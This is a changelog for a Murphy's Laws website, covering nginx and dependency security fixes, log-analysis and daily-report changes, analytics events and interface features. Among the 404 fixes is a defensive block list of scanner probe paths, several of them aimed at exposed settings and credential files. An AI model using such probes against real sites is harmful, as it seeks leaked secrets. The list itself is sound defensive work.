# Changelog

All notable changes to the Murphy's Laws project will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [2.6.136] - 2026-11-03

### Security
- `glob` is updated from 14.0.7 to 15.0.20 (through scoped overrides for `html-validate` and `@sentry/bundler-plugins`) and `minimatch` from 11.0.10 to 11.0.31 in the root lockfile, with the `minimatch` override floor raised to `^11.0.25`; `backend/package-lock.json` took the same `minimatch` in #629. This closes the open Dependabot alerts for both packages. Both are development tools only. Root bumped to `2.9.150`.
- `js-yaml` under `cosmiconfig` (used by `stylelint`) is updated from 4.3.2 to 4.3.3 in the root lockfile, which closes GHSA-2XRW-5P2Q-H55J (resource consumption, high severity). It is a development tool only; the pre-push audit began failing on the advisory. Root bumped to `2.9.147`.
- `parse5` is updated from 8.0.1 to 8.1.1 (with `entities` 9 beneath it) in the root lockfile, which closes GHSA-WP8C-JM64-5G84 (a denial of service through incorrect low-surrogate pairing, high severity). It is pulled in only by `jsdom`, which the web tests use, so nothing shipped was exposed; the pre-push audit began failing on the new advisory. Root bumped to `2.9.119`.
- HTTP/2 is on again for both TLS listeners of `nginx.conf` and of `backend/config/nginx-murphys-laws-enhanced.conf` (`listen 443 ssl http2;`, the nginx 1.24 syntax; the sample stays without `http2_push_preload`). It was switched off on 2026-11-20 for CVE-2026-123007 and CVE-2026-123633. Ubuntu fixed both in nginx `1.24.0-2ubuntu7.20` (USN-9159-1, 2026-11-19), and production runs `1.24.0-2ubuntu7.23` (`dpkg -l nginx`, 2026-12-19). `web/tests/nginx-performance.test.ts` expects `http2` on every TLS listener and no other `http2` directive, `shared/docs/DEPLOYMENT.md` says how to check it, the comment in `web/index.html` no longer mentions HTTP/2 being off, and the `TODO.md` item is removed. `nginx -t` was not run locally (nginx is not installed on the development Mac); the nginx config CI job and the deploy run it. The effect on the Law of the Day LCP (1.66 to 2.00 s over HTTP/1.1 in three mobile Lighthouse runs on 2026-12-17) is not measured yet. Bump: root 2.9.75, backend 2.3.168, web 3.7.56.

### Changed
- The `triage-user-agents` skill may now force-push the branch of its own pull request with a pinned `--force-with-lease`, rebases that same pull request on a conflict instead of replacing it, and rebase-merges with `--admin` once every check is green (CodeQL included, which `--admin` would otherwise get past), `main` has not moved, Codex is clean and every thread is resolved. `AGENTS.md` names that force push in its exception, next to `triage-404s`. Markdown only, so no version bump.
- The `triage-404s` skill now carries its own PR through to the merge: it may force-push that branch with a pinned `--force-with-lease` and rebase-merge with `--admin` once every check is green and Codex has no findings. `AGENTS.md` names that force push as the one exception to its rule. Markdown only, so no version bump.

### Fixed
- The daily report's traffic summary calls `bash` with a literal argument list, which clears CodeQL alert 48 (`js/shell-command-injection-from-environment`, a false positive: the log path was already a quoted positional argument). A failure to run it is now logged. Bump: root 2.9.151, backend 2.3.188.
- The Daily Status Report's access-log sections cover the whole previous UTC day. The report goes out at 05:00 UTC and nginx rotates at midnight, so they only ever saw 00:00 to 05:00. That is the log analysis, attack detection, nginx analysis, Traffic & Bandwidth and the attack row at the top; each section names the day under "Day covered", and `log-analyzer.sh` now defaults to yesterday and reads the rotated logs. Their 30-day charts count whole days too and end at yesterday. Days already stored in the chart history held five-hour counts, so those numbers are dropped and recounted from the rotated logs (14 days; older days and past attack counts stay empty). Failed SSH logins, rate limiting and API errors are unchanged. Bump: root 2.9.149, backend 2.3.187.
- Probes from the 404 report of 30 December 2026, and from the access log below its top 10, are dropped with a 444 by the `$scanner_path` map: `/v1/models`, `/v2/_catalog` and environment-prefixed settings files such as `/prod_appsettings.json` and `/dev-appsettings.json`. A Law of the Day test that picked for `2026-01-01`, which is 364 days before 31 December 2026 and so collided with its own history row, now picks for dates in 2000. Bump: root 2.9.147, web 3.8.15, backend 2.3.185.
- The moderation page now shows what a corollary belongs to: a corollary card names its parent law, quotes it with its status, and blocks "Approve corollary" with the reason while that law is not published. The list reloads when a card on it would be left out of date. Bump: root 2.9.146, backend 2.3.184.
- The privacy page no longer says that everything the site keeps in your browser stays on your device: it now excepts what the sections below say is sent to Google Analytics or Pendo. The sentence is corrected in all eight translations too, checked by their native readers on 2026-12-26. Bump: root 2.9.136, web 3.8.6.
- A law opened inside the app by its address name now gets its own page title; it kept the previous page's. A category or law that loads after you left no longer renames the page you are on. In-app page views are counted once when the Google script loads while one is waiting, sent when you leave the site, and carry the page's path where it has no title of its own. Analytics allowed again after being withdrawn while the script loaded now starts. Bump: root 2.9.134, web 3.8.4.
- An in-app page view still waiting for its title is sent as soon as the visitor leaves, before the next page's code has loaded, so it is no longer counted at the next page's address. Bump: root 2.9.133, web 3.8.3.
- Google Analytics events are checked against the visitor's consent each time, and those held while the Google script loads are dropped when analytics is withdrawn, including from another tab. An in-app page view is sent once the new page has set its title, at its final address, or after 3 seconds or on leaving it if it has not, and a translated page that reloads is counted once. The privacy page says Google Analytics receives the address of the page you came from. Bump: root 2.9.131, web 3.8.1.
- The rest of the 404s in the access log of 26 December 2026, below the report's top 10. Guessed names for files and pages we publish now answer a 301: `/contacts`, `/manifest.json`, `/api/v1/swagger.json` and `favicon.ico` under `/assets/`, `/static/`, `/images/`, `/img/` and `/icon/`. Probes are dropped by the `$scanner_path` map with a 444: `/_fragment`, `/my.policy`, `/PSIA`, `/onvif`, `/catdv`, `/plugins/system/`, `/api/v1/auto_login`, `/account.json`, `/opencode.json` and any `.stage`, `.tmp` or `.release` file. Left alone: discovery probes, the `llms.txt` variants, `/app-ads.txt`, `/pendo.js`, the careers, forum and CMS-folder guesses and random one-off paths, and `/id/sitemap_index.xml`, because `nginx.conf` names no locale. Bump: root 2.9.129, web 3.7.95.
- The addresses of 26 duplicate laws that were deleted, mostly by a merge (`/law/1917`, `/law/1933`, `/law/2143`, `/law/2263` and 22 more) now answer a 301 to the copy that was kept instead of a 404; Meta's crawlers still requested them. Each rule keeps the query string. The remaining addresses in the 404 report of 26 December 2026 (rejected empty or test laws, `/.well-known/agent-card.json`, `/.well-known/ai-catalog.json`, `/sellers.json`) stay 404. Bump: root 2.9.126, web 3.7.93.
- The enhanced security monitor mails and logs every new root login, not only the last ten, before it marks them as reported. Bump: root 2.9.123, backend 2.3.178.

### Added
- The daily status report has a "CONSENT BAR" section: how often the bar was shown, how many answers it got, and the share that allowed analytics and advertising over seven days. To fill it, the site now also counts the bar being shown (crawlers left out) and records which groups a first answer allowed; a later change of choice is no longer counted. The counts stay anonymous (migration 035). Privacy page 1.6.0 says so, in English and in all eight translations, checked by their native readers on 2026-12-27. nginx logs none of the count requests, so their IP addresses are not written to the access or error logs, and the report says advertising is not known, rather than unanswered, when the only answers come from the older counter. Bump: root 2.9.139, backend 2.3.182, web 3.8.9.
- Google Analytics now shows what became of the footer ad and how a visit arrived (issue #456, phases 2 and 3). A new `ad_slot_status` event is sent at most once per page load with `ad_status` `filled`, `unfilled` or `blocked` (the AdSense script failed to load; a lower bound, since many blockers stop analytics too). The arrival source (the same classes as the daily report) and the first page of the tab's session are added as `entry_source` and `landing_path` to the product events sent to Google Analytics and to the Pendo Track Events, and in-app page changes are now sent as page views. Analytics events raised while the Google script is still loading are held and sent after it, so they are no longer dropped. Only visitors who allowed analytics are counted, and the privacy page (version 1.5.0) says what is added. Bump: root 2.9.130, web 3.8.0.
- The daily report has a "VISITORS" section for the previous UTC day, counted from the nginx access log so it holds when analytics is declined or blocked: browser visitors (address and browser pairs that loaded a page and downloaded the app's JavaScript bundle), their page loads, how they arrived (direct, search, AI assistant, social, other) and the ten top landing pages. Service worker downloads are not counted as visits. Totals only, no addresses. It is an estimate (a returning visitor with a cached copy is missed). Phase 4 of issue 456. Bump: root 2.9.127, backend 2.3.180.
- A CodeQL or iOS CI run that fails because GitHub never assigned a hosted runner to one of its jobs now has its failed jobs re-run automatically (`.github/workflows/rerun-unacquired-runners.yml` and `scripts/rerun-unacquired-runners.mjs`), with at most three attempts in all. A run with no such job is left alone (beside a lost job, every failed job is re-run), and nothing is re-run once a newer run exists on the branch. The workflow only takes effect from `main`, and whether a re-run it starts triggers it again (for the third attempt) is not yet confirmed. Bump: root 2.9.124.
- The server's two security monitors are now in the repository: `backend/scripts/security-monitor.sh` and `enhanced-security-monitor.sh`, with their schedules in `backend/config/cron.d/` (every 6 hours, as root). They existed only on the server, where the schedules had no user field, so cron rejected them. The deploy does not install them; `shared/docs/DEPLOY-MONITORING.md` says how. Compared with the server's originals: the alert address comes from `ALERT_EMAIL` or `EMAIL_TO` through `alert-email.sh` instead of being written in the script (an undelivered alert exits 2); only sshd's own lines count as a root login (by password or key), so a logged `sudo` search no longer raises one; each login is mailed once, with its log line, and the rotated log is read too; logins from the two DigitalOcean ranges are logged as warnings; an unreadable log, disk figure or certificate, and a `murphys-api` missing from PM2, now raise an alert instead of passing; `ssh.socket` counts as SSH running; errors reach the log through the cron line; the certificate check uses `openssl x509 -checkend` and no longer names the number of days; the PM2 check also counts errored processes, finds `pm2` on the `PATH` and warns when it cannot list them. Bump: root 2.9.122, backend 2.3.177.

### Changed
- The daily report's "Suspicious User Agents" section no longer lists Cachy's ExperimentalSearchBot (298 requests on 2026-12-30, mostly from an address in the list Cachy publishes), Conare's ConareBot (14 requests) or X's Twitterbot (its link-card fetcher). `experimentalsearchbot`, `conarebot` and `twitterbot` are added to `KNOWN_BOT_REGEX` in `backend/scripts/log-analyzer.sh`; this only hides them from the report, nothing is blocked. Left listed: Taktikal-Scanner and Palo Alto Cortex Xpanse (scanners), keys-so-bot (no owner or URL), and `TestUserAgent`, the `(Gort)` Safari 8 agent and the browser-like Chrome agents (no crawler name to match). Backend bumped to `2.3.186`; root to `2.9.148`.
- The eight translations of the privacy page are at version 1.5.0, and the German privacy page and "Murphy's Law vs Sod's Law" now address the reader with "du", like the rest of the German site. Each page was checked by its native reader on 2026-12-26. Bump: root 2.9.132, web 3.8.2.
- On a law page the one ad now sits directly under the law, with its "Advertisement" label, instead of at the top of the footer, about three phone screens down. It is still one ad per full page load, only with advertising consent, and none on in-app page changes. It waits for the law to be on screen, so a slow answer no longer loses it; when the law cannot be loaded, the page shows no ad. The ad's height is reserved when the law appears, so that filling it does not push the page down. The label and border appear only once it is filled, and the room is given up when the ad script cannot be loaded or the slot is left unfilled. Leaving the page before it has loaded no longer puts a second ad in the footer. Other pages are unchanged. A short law now asks for the ad script too: the whole page is judged, not the law card alone. Bump: root 2.9.144, web 3.8.14.
- The daily report's "Suspicious User Agents" section no longer lists SiteIndices' SiteIndicesBot (6 requests on 2026-12-26 from one address that fetched only `/robots.txt` and `/`, as its info page says). This only hides it; nothing is blocked. Left listed: InternetData.io, ModatScanner and Palo Alto Cortex Xpanse (scanners); domains-distillery (a security vendor's domain classifier run from a scan-egress host); with no confirmed owner, OpenAgentRankBot, reddict-research, keys-so-bot and dead-link-checker; and a plain Chrome 159 browser string. Backend bumped to `2.3.179`; root to `2.9.125`.
- The daily report's Suspicious User Agents section no longer lists MirendilBot (crawler.mirendil.dev), TokenFoundryBot (it names an alibaba.com contact address) or Slack-ImgProxy (Slack's link-preview image proxy, which fetched `/social/home.png` and `/favicon.ico`); `KNOWN_BOT_REGEX` in `backend/scripts/log-analyzer.sh` gains `mirendilbot`, `tokenfoundrybot` and `slack-imgproxy`, and the test table has one realistic User-Agent for each. This only hides them from the report; nothing is blocked. Left listed on purpose: `TestUserAgent` (may be the owner's own test), `quillbot.com` (a bare domain with no owner page), `research-scanner` and `FlowIQLabsBot` (they say `scan`, so the scan rule always lists them) and the browser-looking Chrome agents (no crawler name to match). Bump: root 2.9.120, backend 2.3.176.
- The de, es, fr, id, ja, pt, ru and zh translations are current again: `nav.favorites` ("My Saved Laws") in each `chrome.json`, and the consent paragraph of each `privacy.md` now names the "Analytics only" button and the anonymous daily count of consent answers. The 16 `stale-allowlist.json` entries are gone, and the native reader's review is dated 2026-12-21. Bump: root 2.9.114, web 3.7.88.
- The law page's "Send us a source" and "Report an issue" links (in the app and in the prerendered page) open `/contact?law=<slug>` (`?law=<id>` for a law with no slug yet) instead of `/contact`, built by `lawContactPath` in `web/src/utils/law-enrichment.ts`. The Contact page fills its email link from that value: the subject and body name the law's page address at once, and its title (or its text, shortened to 80 characters, when it has none) once the law loads; a failed load keeps the address, and a value that is not a slug or id leaves the plain address. The Contact page asked which law needed attention, but nothing carried it over, so a reader had to copy it by hand. Version numbers are not bumped in this change. Bump: root 2.9.113, web 3.7.87.
- The `search_result_opened` Pendo Track Event sent when a visitor opens a law from the Browse results list now carries `search_surface: 'browse'`, as category pages already send `search_surface: 'category_detail'`, so Browse opens (title link, card click, "Read the full law" cue and keyboard) can be counted apart from category page opens. `browse` is added to the `SearchSurface` type and the Browse tests expect it. Bump: root 2.9.106, web 3.7.80.
- Trending Now cards (on the home page and beside Browse) show the "Read the full law" link ("See the law this corollary belongs to" for a corollary) under each law, as Browse and category lists do, so a visitor who has read the whole law on the card has a reason and a target to open its page. `Trending` passes `showLawPageCue: true` to `renderLawCards`; `web/tests/trending.test.ts` checks the link on each card. Bump: root 2.9.93, web 3.7.67.
- The home page shows Trending Now right after the Law of the Day, ahead of the daily email signup and Browse by Theme, for every visitor, so more laws to open come before the signup form. The `homepage-module-order-v1` order experiment no longer splits visitors on the home page (`web/src/views/home.ts` no longer reads or reports a variant, and the law page no longer reports an outcome for it; `web/src/utils/experiments.ts` is removed), and `web/tests/home.test.ts` checks the new order. Bump: root 2.9.94, web 3.7.68.
- The header's favorites link (`nav.favorites`) reads "My Saved Laws" instead of "Browse My Favorites Laws", so visitors can tell the page holds only the laws they saved in their own browser, not a shared list. The eight locales' `chrome.json` are allowlisted as stale in `shared/content-i18n/stale-allowlist.json` until their strings are updated; until then they keep their current translation. The `/favorites` page title is unchanged. Bump: root 2.9.95, web 3.7.69.
- The My Favorites empty state now shows how to save a law: a new line, "Select the bookmark on any law to save it here.", with the bookmark icon that the law page and law cards use for saving. The line is in the app's empty state (`web/src/views/favorites.ts`), in its template (`web/src/views/templates/favorites.html`) and in the prerendered page (`buildStaticFavoritesContent` in `web/scripts/ssg.ts`). The empty state now hydrates its icons when it is shown after Clear All or after the last favorite is removed, so the icon appears then too. `web/tests/favorites-view.test.ts` and `web/tests/ssg.test.ts` check the new line. Bump: root 2.9.96, web 3.7.70.
- The "Update Available" toast remembers when a visitor picks Later. The time is kept in localStorage (`pwa_update_later`), and the toast stays hidden for a week after it (`UPDATE_LATER_HOLD_MS`), on the same page and on later visits, even once the new version has waited a week. Until now Later saved nothing, so after a week the toast came back on every page load for the same version. The Later time is forgotten with the first-seen date, when the update is applied or no new version is waiting, so the next version is not held back. `handleNeedRefresh` in `web/src/utils/update-policy.ts` passes a Later callback to `showUpdateAvailable`, and `web/tests/update-policy.test.ts` and `web/tests/update-notification.test.ts` cover it. Bump: root 2.9.98, web 3.7.72.
- The vote buttons of the home Law of the Day show a visible "Upvote" and "Downvote" label beside the thumb and the count (`web/src/components/templates/law-of-day.html`), like the visible "Save" label on the law page. Before, the label was visually hidden, so a visitor on a phone saw only an icon and a number that could read as a statistic. Each button's accessible name is still "Upvote this law <count>" or "Downvote this law <count>", and it starts with the visible word (WCAG 2.5.3, Label in Name). `web/tests/law-of-day.test.ts` checks the visible labels. The labels use the text color (a button's own color is the light primary-button foreground, which was invisible in light mode) and the card footer wraps on narrow screens. Bump: root 2.9.101, web 3.7.75.
- A law opened from the Top Voted, Trending or Recently Added card on Browse now sends the `search_result_opened` Pendo Track Event, as one opened from the results list does. It carries `search_surface: 'browse'`, `browse_section` (`top_voted`, `trending` or `recently_added`), the law id, its 1-based rank in that card and the open method (card click, title link or keyboard); search properties, page and result count are left out, since the cards only show without a search. Opens from the results list now carry `search_surface: 'browse'` and `browse_section: 'results'` too, so Browse opens can be told apart from category page opens (`category_detail`). The empty search suggestions are still not reported. `web/tests/browse.test.ts` covers each card and open method. No version bump yet.
- `/origin-story` closes its article text with a "Read the Laws It Started" section, before the source notes and further reading, that links to five laws in the archive by their slugs: the original law (`/law/if-anything-can-go-wrong-it-will`) and four of its best-known corollaries. The article text used to link only to categories and the examples page, and its last links went to other sites. The eight translated copies of the page are now stale and are listed in `shared/content-i18n/stale-allowlist.json` until they are translated again. The `TODO.md` item to translate the section is added. Bump: root 2.9.117, web 3.7.90, iOS 1.2.21, Android 1.2.23.
- `/why-murphys-law-feels-true` has a head title of "Why Murphy's Law Feels True - Murphy's Law Archive" (51 characters, keyword first) in the prerender (`headTitle` in `web/scripts/ssg.ts`) and in the app (`document.title`); the pun headline stays as the H1 and the article schema headline, while the Open Graph and Twitter titles follow the new head title. It was 93 characters and search results truncated it. `/murphys-law-project-management` already had a 57-character head title; `web/tests/search-snippets.test.ts` now checks both at 60 or fewer, and the view test checks the app title. The eight translated copies take their head title from their own front-matter `title`, which is short already (the longest, Indonesian, is 47 characters before the site-name suffix), so they need no change. The `TODO.md` item is removed. Bump: root 2.9.87, web 3.7.62.
- The de, es, fr, id, ja, pt, ru and zh copies of `/origin-story` have the "Read the Laws It Started" section (the five links into the archive, with the intro line and a short note after each link), so the localized pages match the English page again. The native readers of each language read the section on 2026-12-21, and each page's `source_hash` and `native_reviewed_on` are updated. The eight `origin-story.md` entries are removed from `shared/content-i18n/stale-allowlist.json`, which is now empty, and so is the matching `TODO.md` item. The law pages the links open are English only; the link text is translated. Bump: root 2.9.118, web 3.7.91.

### Added
- Clicks on links in the text of an article that has an archive block (the origin story, the examples hub and pages, and the other mapped articles) are now reported as the `article_cta_clicked` Pendo Track Event with `position: 'article_text'` and the link's `href` as `target`, external citations included, next to the `next_steps`, `end_of_article` and `featured_laws` positions. A link to a category page also sends `category.click` with `surface: 'article'`, as the archive buttons do. The new `position` value may need adding to the event's properties in Pendo. Versions are not bumped in this change. Links to a place on the same page (`#...`) are not reported. Bump: root 2.9.102, web 3.7.76.
- The home Law of the Day upvote and downvote buttons carry `data-surface="law_of_day"`. They share their classes and `data-vote` with the law page buttons, so a Pendo tag can now target the home buttons alone, and a missing click there is a missing vote, not a tag that matched the wrong buttons. `web/tests/law-of-day.test.ts` checks the marker. Bump: root 2.9.100, web 3.7.74.
- My Favorites now sends two Pendo Track Events, so a visit that ends on the empty page can be told apart from one that finds saved laws to reopen (a page view can't tell them apart). `favorites_viewed` is sent once when the page opens, with `favorites_count` and `is_empty` (not again when removing a law or Clear All re-renders the page, and not when the feature is off). `favorite_law_opened` is sent when a visitor opens a saved law from the list, with `law_id`, `position` (its 1-based place in the list), `favorites_count` and `open_method` (`card_click`, `title_link` or `keyboard`). Both must be registered in Pendo. Bump: root 2.9.91, web 3.7.65.
- The consent bar has an "Analytics only" button next to "Accept all" and "Reject all", in the same style. It allows analytics and diagnostics (Google Analytics, Pendo and Sentry) and leaves advertising off, so a visitor who is fine with analytics but not ads no longer has to open "Manage choices" or choose "Reject all". `web/tests/consent-banner.test.ts` covers the new button. Bump: root 2.9.92, web 3.7.66.
- A law opened from the home page sends the Pendo Track Event `home_law_opened` with the home section it came from (`section`: `trending` or `law-of-day`, the `data-home-zone` of the card or link) and `law_id`, so Trending Now law opens can be told from Law of the Day ones. Clicks on a Trending Now card, its law link and the Law of the Day link are reported, as is a keyboard open of a card; vote, save and share buttons are not. The Law of the Day link is reported in the capture phase, before its own handler navigates, so the event stays on the home page. The event must be registered in Pendo. Bump: root 2.9.97, web 3.7.71.
- Saving a choice on the consent bar or in the Privacy choices dialog now adds one to an anonymous daily count of answers (a changed answer counts again, so the counts are answers, not visitors) on the site's own server (`POST /api/v1/consent-choices` with `{ "choice": "accepted" | "rejected" }`, where accepted means "Analytics and diagnostics" was allowed), so the share of visits that analytics can no longer record since the bar launched can be compared with the server's page views. The browser sends only the answer (no visitor ID, cookies or storage, `credentials: 'omit'`, `keepalive` so a withdrawal's reload does not cut it off), and only on the production site; a failed request is ignored. The server keeps one row per UTC day and answer in the new `consent_choice_counts` table (migration 034) and stores no IP address; the client address is used only in memory for a new `consent` rate limit of 10 per minute. The route is a regex route, outside the documented OpenAPI contract like the subscription and push ones. The privacy page names the count. The table is listed in the database sanitizer's allowlist (`ALLOWED_TABLES` in `backend/scripts/sanitize-db-copy.sh`) as it holds no visitor data; the route is open to anyone, so a count can be inflated, which the per-IP limit only slows. Bump: root 2.9.99, backend 2.3.173, web 3.7.73.
- When building a file from the header Download menu fails, the menu now stays open with "Couldn't create the file. Try again." under the formats, tied to the chosen item as its description (a plain paragraph, since a menu may only own menu items), and sends the new Pendo Track Event `content_export_failed` (`format`, `content_type`, `page_path`, `trigger_method`, `error_message`). Before, a thrown error skipped `content_exported` and showed nothing, so a failed export looked like a visitor who gave up. The message goes away on the next try or when the menu closes. It is also set in a screen reader status region beside the menu (the visible copy is hidden from assistive technology, as a menu may only hold menu items), so a failure is announced even when the chosen item already has focus. The new Track Event name must be registered in Pendo. Bump: root 2.9.111, web 3.7.85.
- The header Download menu now sends two more Pendo Track Events, so a visitor who changed their mind can be told apart from one whose download failed. `export_format_selected` (`format`, `content_type`, `page_path`, `trigger_method`) is sent when a visitor picks a format, before the file is built, so a failed export still shows which format was picked. `export_menu_dismissed` (`close_method` of `escape`, `tab` or `outside_click`, `content_type`, `format_count`, `page_path`) is sent when the open menu closes by Escape, Tab or a click outside it before any format was picked; closing it with the Download button, a page change or another header menu sends nothing. Both events must be registered in Pendo. `web/tests/export-menu.test.ts` covers them. Bump: root 2.9.112, web 3.7.86.
- A visitor can send a source or correction from the law page, with the law already named, instead of going to the Contact page and writing an email that names no law.
  - Page: the "Report an issue" link of the "Source status" section, or the "Send us a source" link of the "Origin and history" section when the law has one, becomes a "Suggest a source" button that opens a short form in place. Only the section on screen gets it. The form takes a note (10 to 2,000 characters), an optional link to the source and an optional email, and has a hidden spam-trap field. Send stays off until the note is long enough and while a request is waiting. After sending, the form thanks the visitor and says a person checks the note. When sending fails, the message is followed by a link to this law's Contact page, since the form replaced the only link to it; closing the form while a note is still sending drops that note's answer, so a reopened draft is never shown as sent. The static pages keep the links, which open the law's own Contact page address, and the prerendered "Report an issue" links now carry `data-law-report-link` and the origin link `data-suggest-source-link`, so they can be tagged.
  - API: `POST /api/v1/laws/{id}/source-suggestions` (`note`, optional `source_url` and `email`) emails the moderators "Source suggestion for law N" with the law's ID, page, title and text, and the visitor's address as Reply-To. Nothing is stored. It uses the `submit` rate limit and a 16 KB body limit, answers 202, 400 for a bad ID or field, 404 for a law that is not published, 503 when email is not set up (pointing to the Contact page) and 500 when sending fails. The OpenAPI document and `shared/docs/API.md` describe it. The SDK, CLI and MCP server do not call it.
  - Also: the new Pendo Track Events `law_source_suggested` and `law_source_suggestion_failed` (law ID, section, note length and flags only, never the note, link or address) must be registered in Pendo. Opening the form records the `law.source_suggest_click` product event. Bump: root 2.9.115, backend 2.3.174, web 3.7.89.
- The daily status report's "NGINX ACCESS LOG ANALYSIS" section lists today's server page views of the home page and the law pages under "Page views today (crawlers left out)", right after the total requests. A page view is a GET of `/` or `/law/<slug or id>` (the query string is ignored) answered with 2xx or 304, from a User-Agent that does not name itself a bot, crawler or spider. `log-analyzer.sh --format json` gives it as `pageViews` (`{ home, law }`, zeros when the access log is missing), and the report leaves the lines out when the installed analyzer predates it. Analytics only record visitors who accept the consent bar, so this is the baseline to tell lost records from a real drop in traffic. Bump: root 2.9.116, backend 2.3.175.
- A visit to a category page whose slug is the string `null` or `undefined` (the `GET /category/null` crawler requests whose source is still unknown) now leaves a Sentry breadcrumb and an info-level message, `Category route opened with a placeholder slug`, with the slug, the same-site referrer path (no query or hash; another site's referrer is dropped) and the page the app showed before, so an occurrence shows where it came from. Sentry only starts after a visitor accepts analytics, so a crawler that never answers the prompt reports nothing; the server-side log of the referrer and user agent (still in `TODO.md`) is what can catch a crawler. The page answers as before and no routing changed. Bump: root 2.9.88, web 3.7.63.
- An old-engine regression check: `npm run lint` now runs `stylelint-no-unsupported-browser-features` over the web CSS against the target `chrome 80` (a conservative lint target from the `Silk/80` user agent sample, not a verified Kindle engine; recorded in `web/DESIGN.md`), so a new flex `gap`, `:has()` or `:dir()` rule fails. The 90 existing flex `gap` rules and 29 `:has()` / `:dir()` / `:where()` / `display: contents` rules carry a named, commented single-rule disable; the flex gap ones are listed as debt in `TODO.md`. Progressive-enhancement features and two plugin or style-rule conflicts (range media queries, `:not()` lists) are ignored for the whole check, each with its reason in `web/DESIGN.md`. `web/tests/stylelint-old-engine.test.ts` lints snippets with the real config. Bump: root 2.9.90, web 3.7.64.
- `npm run seo:audit` (part of the web build) now fails when a built page holds `/category/null` or `/category/undefined` in any link, canonical, script or JSON-LD, or when the sitemap lists one, so a category link built from a missing slug is caught before it ships (the source of the `GET /category/null` crawler requests is still unknown). Bump: root 2.9.82, web 3.7.60.
- The Android app has a WhatsApp share button next to X, Facebook, LinkedIn, Reddit and Email, on the law page and on the home screen's Law of the Day. It opens `https://wa.me/?text=<title> <address>` pinned to `com.whatsapp` (the law's address from `lawShareUrl`, its slug or its id when it has none, spaces as `%20`); when WhatsApp is not installed it hands the same text to the system share sheet instead (any other failure of the direct launch is logged first), and if no app can take the text either, a short "Couldn't open a share option" toast says so, so the button never fails silently. `SocialPlatform.WHATSAPP`, `SocialShareHelper.buildShareUrl`, `whatsAppText` and the launch, fallback and failure paths (with mocked `Intent`, `Log` and `Toast`) are covered by unit tests, and the home screen's instrumented test now expects the button. Six buttons do not fit beside the vote buttons on a phone (the sixth was cut off on the emulator), and the share group itself would not fit a 320dp-wide card, so both rows wrap (`FlowRow`) and the share buttons sit under the votes. The `TODO.md` item is removed; the iOS item stays. Bump: root 2.9.84, Android 1.2.22 (29).
- A law added after the last static build is served by the backend with the app's law page markup above the fold, so its largest contentful paint is as early as a prerendered page's (issue #453, item 5). The injected page used the old card (`law-text` quote without `lod-quote-large`, a plain card without the footer, no breadcrumb); it now writes the breadcrumb and the law card (large quote, attribution, disabled vote, save and navigation buttons with the vote counts). The markup moved from `web/scripts/ssg.ts` into `shared/modules/law-card-markup.ts`, which the build and `HtmlInjectionService` both render from; the build's test and the backend's test each pin their call to it. Only a multi-word title gets the accent on its first word now, as in the app and the build (the backend used to accent a one-word title too), and law text containing `$&` or `$'` is written as it is. Sections under the card are still added by the app. Bump: root 2.9.69, backend 2.3.165, web 3.7.53.
- The emoji on the 39 single-law posters are now the Noto Emoji by Google (Apache License 2.0), in place of the Apple, Noto or Segoe system emoji, which are not under an open licence. Each is drawn as vector artwork, the same size and place as before, in the PNGs (redrawn 7200 x 10800), in the editable SVGs (a nested `<svg id="emoji">` with the Noto attribution in a comment) and in the outlined SVGs, which keep it as vectors instead of an embedded PNG cut-out, so they shrink from about 68 MB to 10 MB in all and the picture prints sharply at any size. The outlined-SVG script cuts an emoji out of the PNG only when a poster still sets one in an emoji font. The posters page's "Use and credit" note no longer says "free for personal use, do not sell", which contradicted the site's CC0 licence: the posters are free for any use under CC0 1.0, credit is optional, and the emoji are credited to Noto Emoji (Apache 2.0) in it, and `posters-output/NOTICE.md` and `posters-output/LICENSE-noto-emoji.txt` carry the notice. Bump: root 2.9.64, web 3.7.48.
- Every poster on `/posters` can be downloaded as an SVG as well as a PNG. Each tile has a second button, "Download <name> poster (SVG)", with its size read out; the SVG is 24 x 36 in (`viewBox` 2400 x 3600) and prints sharply at any size. All text in it is converted to outlines, so it needs no font and looks the same in a browser, Illustrator, Inkscape or a print shop's software; the editable posters in `posters-output/svg/` (live Work Sans text) are unchanged. The picture on a single-law poster is the emoji, which cannot be outlined: it is cut from the print PNG at the PNG's own resolution (found by comparing the PNG with a drawing of the outlined text alone, so a picture that reaches above its group or over the law's last line is kept whole) and embedded as an image, so a single-law SVG is about 2 MB and a collection SVG about 200 KB. The outlines are made by `web/scripts/outline-poster-svgs.ts` (fontkit, Work Sans at the weight of each line, with its kerning and the poster's letter-spacing), run by `npm run posters` in `web/`, and written to `posters-output/svg-outlined/`, which is committed like the PNGs. The catalog gains `svgBytes`; `copy-print-posters.ts` copies the SVGs into `dist/posters/print/` and fails the build if one is missing; the development server serves `/posters/print/<slug>.svg`. A test renders three outlined posters and compares them with their PNGs. The intro now reads "<n> posters, free to download and print. Choose a single-law poster, or a collection. Each is a 2:3 PNG or SVG on a white background, made for a 24 x 36 in poster.", the page description and the "How to print" list mention the SVG. Bump: root 2.9.63, web 3.7.47.
- A visitor can add a corollary to a law that is already published, from the law page. A person approves it before it is shown.
  - Page: the footer line of the Corollaries section ("Corollaries are added when you submit a law") becomes an "Add a corollary" button that opens a form in place. A law with no corollaries gets the same button, and a law that already has 5 gets a note instead. A corollary's own page and the static pages get no form.
  - Form: the corollary text (10 to 1,000 characters), an optional name, an optional credit name and email, "Stay anonymous", a hidden spam-trap field and the CC0 terms. Submit stays off until the text and terms are done and while a request is waiting for its answer; a "Still needed" line lists only what is missing; a "may already be listed" hint does not block sending. After sending, the form says it was received and will appear once a person approves it. A failure in analytics after the corollary is saved never shows as a failed submission.
  - API: `POST /api/v1/laws` takes `parent_id` (not with `category_id` or `corollaries`). The corollary is stored `in_review`, copies the parent's categories, uses the `submit` rate limit and reaches the moderator email ("New Murphy's Law Corollary Submitted! (ID: X, for law Y)") and the review queue. An unknown or unpublished parent answers 404 "We couldn't find this law.". A repeat of the parent or of a live corollary answers 400, and so does a parent that already has 5 live corollaries (rejected ones do not count here). A credit name or email that is not text, a name over 100 characters, or an email that is not an address answers 400. The email, if given, is stored on the corollary's attribution; approving a corollary still sends no thank-you.
  - Moderation: the corollary is stored with `first_seen_file_path` `web-corollary`. Until it is first approved it is a card of its own in the queue, even when its law is in review, and approving or rejecting its law does not publish it (rejecting the law rejects it too). Once approved it follows its law like any other corollary. Corollaries sent with a law are still published with it. Restoring a rejected corollary into a law that already has 5 live ones is refused (400).
